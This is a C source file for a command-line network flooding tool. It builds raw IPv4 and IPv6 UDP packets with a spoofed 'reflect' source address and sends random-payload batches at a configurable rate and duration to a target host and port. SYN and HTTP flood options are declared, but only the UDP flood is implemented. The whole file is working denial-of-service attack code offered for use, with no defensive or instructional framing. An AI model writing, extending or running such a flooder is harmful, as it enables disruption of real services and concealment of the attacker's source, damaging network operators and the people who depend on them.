#define _GNU_SOURCE
#include <errno.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <string.h>
#include <sys/socket.h>
#include <netdb.h>
#include <sys/socket.h>
#include <getopt.h>
#include <netinet/ip.h>
#include <netinet/ip6.h>
#include <netinet/udp.h>
#include <time.h>


struct ip_storage {
    int family;  
    union {
        struct in_addr  v4;
        struct in6_addr v6;
    };
} typedef ip_storage;

struct target_socket {
    socklen_t sock_len;
    struct sockaddr_storage sockaddr;
    unsigned int port;
} typedef target_socket;

enum method {
    SYN_FLOOD,
    UDP_FLOOD,
    HTTP_FLOOD,
} typedef method;

enum pacing {
    BURST,
    SPREAD
} typedef pacing;


struct options {
    target_socket target;
    method method;
    pacing pacing;
    unsigned long rate;
    unsigned long duration;
    ip_storage reflect;
} typedef options;



static options opts = {0};


struct ip6_hdr build_ip6_header(uint16_t data_size) {
    struct ip6_hdr ip6_header;
    ip6_header.ip6_ctlun.ip6_un1.ip6_un1_flow = htonl(
	(6 << (32-4))  | // version 
        (0xB8 << (32-12)) | // traffic class
        (0)); // flow label
    ip6_header.ip6_ctlun.ip6_un1.ip6_un1_plen = htons(data_size);
    ip6_header.ip6_ctlun.ip6_un1.ip6_un1_nxt = IPPROTO_UDP;
    ip6_header.ip6_ctlun.ip6_un1.ip6_un1_hlim = 64;
    ip6_header.ip6_dst = ((struct sockaddr_in6 *)&opts.target.sockaddr)->sin6_addr;
    ip6_header.ip6_src = opts.reflect.v6;
    return ip6_header;

}

struct ip build_ip_header(uint data_size) {
// 0b10001100
    //TODO: make a fake src in_addr struct
    struct ip ip_header;
    ip_header.ip_v = 4; // latest version
    ip_header.ip_hl = 5; // min size for normal header
    ip_header.ip_tos = 0xB8; // low delay, high throughput, priority
    ip_header.ip_len = htons(sizeof(struct ip) + data_size); // ip + udp header length
    ip_header.ip_id = 0; // let kernel fill in
    ip_header.ip_off = 0;
    ip_header.ip_ttl = 64;
    ip_header.ip_p = IPPROTO_UDP;
    ip_header.ip_sum = 0; // let kernel fill in
    ip_header.ip_src = opts.reflect.v4; // random address
    ip_header.ip_dst = ((struct sockaddr_in *)&opts.target.sockaddr)->sin_addr;
    return ip_header;
};


struct udphdr build_udp_header(uint data_size) {

    struct udphdr udp_header;

    udp_header.check = 0; // dont care about checksum
    udp_header.dest = htons(opts.target.port);
    udp_header.source = htons(6666);
    udp_header.len = htons(8 + data_size); // minimum size

    return udp_header;

}


uint rand_between(uint min, uint max) {
    return min + rand() % (max - min + 1);
}

void fill_random_bytes(uint8_t *buf, size_t len) {
    for (size_t i = 0; i < len; i++) {
        buf[i] = rand() & 0xFF;
    }
}

void display_options() {
    char target[INET6_ADDRSTRLEN], reflect[INET6_ADDRSTRLEN];
    if (inet_ntop(opts.target.sockaddr.ss_family, opts.target.sockaddr.ss_family == AF_INET ? (void *)&((struct sockaddr_in *)&opts.target.sockaddr)->sin_addr :(void *)&((struct sockaddr_in6 *)&opts.target.sockaddr)->sin6_addr, target, INET6_ADDRSTRLEN) == NULL) {
	perror("Error Printing Options, inet_ntop");
	return;
    }
    if (opts.reflect.family != 0) {
        if (inet_ntop(opts.reflect.family, opts.reflect.family == AF_INET ? (void *)&opts.reflect.v4 : (void *)&opts.reflect.v6, reflect, INET6_ADDRSTRLEN) == NULL) {
	perror("Error Printing Options, inet_ntop");
	return;
    }

    }

    printf("Target: %s\n", target);
    printf("Method: %s\n", opts.method == SYN_FLOOD ? "syn_flood" : "udp_flood");
    printf("Port: %i\n", opts.target.port);
    printf("Rate: %lu\n", opts.rate);
    printf("Pacing: %s\n", opts.pacing == BURST ? "Burst" : "Spread");
    printf("Reflect IP: %s\n", opts.reflect.family == 0 ? "Not Enabled" : reflect);
    printf("INTERFACE: %i\n", ((struct sockaddr_in6 *)&opts.target.sockaddr)->sin6_scope_id);

}


// args: -t --target [ip (string)] -m --method [string] -p --port [u32] -P --pacing [string] -r --rate [u64 (packets/s)] -R --reflect [ip (string)] -d --duration [u64 (secs)]
// duration == 0 means run until stopped
void parse_arguments(int argc, char **argv) {
    int c, status, port;
    struct addrinfo hints = {0};
    struct addrinfo *res;
    char * ipaddr;

    while (1) {
	int option_index = 0;
	static struct option long_options[] = {
	    {"target", required_argument, NULL, 't'},
	    {"method", required_argument, NULL, 'm'},
	    {"port", required_argument, NULL, 'p'},
	    {"pacing", required_argument, NULL, 'P'},
	    {"rate", required_argument, NULL, 'r'},
	    {"reflect", required_argument, NULL, 'R'},
	    {"duration", required_argument, NULL, 'd'},
	    {NULL, 0, NULL, 0}
	};
	c = getopt_long(argc, argv, ":t:m:p:P:r:R:d:", long_options, &option_index);
	if (c == -1) {
	    if (*ipaddr == '\0' || opts.reflect.family == 0 || port == 0) {
		printf("Please supply a target and port\n");
		exit(EXIT_FAILURE);
	    }

	    hints.ai_family = AF_UNSPEC;
	    hints.ai_socktype = SOCK_RAW;
	    hints.ai_flags = AI_NUMERICHOST;
	    char portstr[6];
	    snprintf(portstr, sizeof(portstr), "%i", port);
	    status = getaddrinfo(ipaddr, NULL, &hints, &res);
	    if (status != 0) {
		printf("getaddrinfo: %s\n", gai_strerror(status));
		exit(EXIT_FAILURE);
	    }

	    memcpy(&opts.target.sockaddr, res->ai_addr, res->ai_addrlen);
	    opts.target.sock_len = res->ai_addrlen;
	    opts.target.port = port;
	    freeaddrinfo(res);

	    break;
	}

	switch (c) {
	    case 't': {
		ipaddr = optarg;
		/*
		if (inet_pton(AF_INET, optarg, &((struct sockaddr_in *)&opts.target)->sin_addr) == 1) {
		    opts.target.ss_family = AF_INET;
		} else if (inet_pton(AF_INET6, optarg, &((struct sockaddr_in6 *)&opts.target)->sin6_addr) == 1) {
		    opts.target.ss_family = AF_INET6;
		} else {
		    printf("Invalid target IP\n");
		    exit(EXIT_FAILURE);
		}*/
		break;
	    }
	    case 'm': {
		if (strncmp(optarg, "syn_flood", 9) == 0) {
		    opts.method = SYN_FLOOD;
		} else if (strncmp(optarg, "udp_flood", 9) == 0) {
		    opts.method = UDP_FLOOD;
		} else {
		    printf("Invalid Method\n");
		    exit(EXIT_FAILURE);
		}
		break;
	    }
	    case 'p': {
		errno = 0;
		char *end;
		long port_t = strtol(optarg, &end, 10);
		if (*end != '\0' || end == optarg || errno == ERANGE || port_t < 1 || port_t > 65535) {
		    printf("Invalid Port Number\n");
		    exit(EXIT_FAILURE);
		};
		port = (unsigned int)port_t;
		break;
	    }
	    case 'P': {
		if (strncmp(optarg, "burst", 9) == 0) {
		    opts.pacing = BURST;
		} else if (strncmp(optarg, "spread", 9) == 0) {
		    opts.pacing = SPREAD;
		} else {
		    printf("Invalid Pacing\n");
		    exit(EXIT_FAILURE);
		}
		break;
	    }
	    case 'r': {
		errno = 0;
		char *end;
		long rate = strtol(optarg, &end, 10);
		if (*end != '\0' || end == optarg || errno == ERANGE || rate < 1) {
		    printf("Invalid Rate\n");
		    exit(EXIT_FAILURE);
		}
		opts.rate = (unsigned long)rate;
		break;
	    }
	    case 'R': {
		if (inet_pton(AF_INET, optarg, &opts.reflect.v4) == 1) {
		    opts.reflect.family = AF_INET;
		} else if (inet_pton(AF_INET6, optarg, &opts.reflect.v6) == 1) {
		    opts.reflect.family = AF_INET6;
		} else {
		    printf("Invalid reflect IP\n");
		    exit(EXIT_FAILURE);
		}
		break;
	    }
	    case 'd': {
		errno = 0;
		char *end;
		long duration = strtol(optarg, &end, 10);
		if (*end != '\0' || end == optarg || errno == ERANGE || duration < 0) {
		    printf("Invalid Duration\n");
		    exit(EXIT_FAILURE);
		}
		opts.duration = (unsigned long)duration;
		break;
	    }
	    case '?': {
		printf("Unknown Option: %c\n", optopt);
		break;
	    }
	    case ':': {
		printf("Missing option for argument %c\n", optopt);
		break;
	    }
	    case 0: {
		// flag set
		break;
	    }
	    case 1: {
		printf("regular arg: %s\n", optarg);
		break;
	    }
	    default: {
		printf("?? getopt returned character code %c ??\n", c);
	    }
	};


    }

}



int main(int argc, char **argv) {

    srand(time(NULL));
    parse_arguments(argc, argv);
    display_options();

    int raw_sock;
    if ((raw_sock = socket(opts.target.sockaddr.ss_family, SOCK_RAW, IPPROTO_RAW)) < 0) {
	perror("socket");
	exit(EXIT_FAILURE);
    };

    int NET_LAYER_HDR_SIZE = opts.target.sockaddr.ss_family == AF_INET ? sizeof(struct ip) : sizeof(struct ip6_hdr);
    int BATCH_SIZE = opts.rate < 100 ? opts.rate : 100;
    long total_packets_sent = 0;
    double batch_interval_sec = (double)BATCH_SIZE / opts.rate;

    struct timespec start, end, ts, next;

    struct mmsghdr msgs[BATCH_SIZE];
    struct iovec iov[BATCH_SIZE];
    uint8_t packets[BATCH_SIZE][sizeof(struct udphdr) + NET_LAYER_HDR_SIZE + 50];

    clock_gettime(CLOCK_MONOTONIC, &start);
    next = start;

    while (1) {
        clock_gettime(CLOCK_MONOTONIC, &end);
	double elapsed = (end.tv_sec  - start.tv_sec) + (end.tv_nsec - start.tv_nsec) / 1e9;
	if (elapsed > opts.duration) {
		break;
	}




	memset(msgs, 0, sizeof(msgs));
	memset(iov, 0, sizeof(iov));
	memset(packets, 0, sizeof(packets));
	for (int i = 0; i < BATCH_SIZE; i++) {


	    int rand_data_size = rand_between(5, 50);
	    struct udphdr udp_header = build_udp_header(rand_data_size);

	    if (opts.target.sockaddr.ss_family == AF_INET) {
		// IPv4
		struct ip ip_header = build_ip_header(rand_data_size + sizeof(struct udphdr));
		memcpy(packets[i], &ip_header, NET_LAYER_HDR_SIZE);
	    } else {
		//must be IPv6
		struct ip6_hdr ip6_header = build_ip6_header(rand_data_size + sizeof(struct udphdr));
		memcpy(packets[i], &ip6_header, NET_LAYER_HDR_SIZE);
	    }

	    memcpy(packets[i] + NET_LAYER_HDR_SIZE, &udp_header, sizeof(udp_header));

	    fill_random_bytes(packets[i] + NET_LAYER_HDR_SIZE + sizeof(struct udphdr), rand_data_size);
	    iov[i].iov_base = packets[i];
	    iov[i].iov_len = NET_LAYER_HDR_SIZE + sizeof(struct udphdr) + rand_data_size; 
	    msgs[i].msg_hdr.msg_name = (struct sockaddr *)&opts.target.sockaddr;
	    msgs[i].msg_hdr.msg_namelen = opts.target.sock_len;
	    msgs[i].msg_hdr.msg_iov = &iov[i];      // pointer to buffer
	    msgs[i].msg_hdr.msg_iovlen = 1;
	    msgs[i].msg_hdr.msg_control = NULL;
	    msgs[i].msg_hdr.msg_controllen = 0;
	    msgs[i].msg_hdr.msg_flags = 0;
	}
	int sent = sendmmsg(raw_sock, msgs, BATCH_SIZE, 0);
	if (sent == -1) {
	    perror("sendmmsg");
	} else {
	    total_packets_sent += sent;
	}

	
	//int n = sendto(raw_sock, packet, ntohs(ip_header.ip_len), 0, (struct sockaddr *)&opts.target.sockaddr, opts.target.sock_len);


	// compute next batch absolute time
	long ns = (long)(batch_interval_sec * 1e9);
	next.tv_nsec += ns;
	if (next.tv_nsec >= 1e9) {
	    next.tv_sec += next.tv_nsec / 1000000000;
	    next.tv_nsec %= 1000000000;
	}

	// sleep until that absolute time
	clock_nanosleep(CLOCK_MONOTONIC, TIMER_ABSTIME, &next, NULL);
    }

    clock_gettime(CLOCK_MONOTONIC, &end);

    double elapsed =
    (end.tv_sec  - start.tv_sec) +
    (end.tv_nsec - start.tv_nsec) / 1e9;

    printf("Elapsed time: %.6f seconds\n", elapsed);
    printf("Packet Send Target: %lu\n", opts.rate * opts.duration);
    printf("Total Packets Sent: %lu\n", total_packets_sent);

}
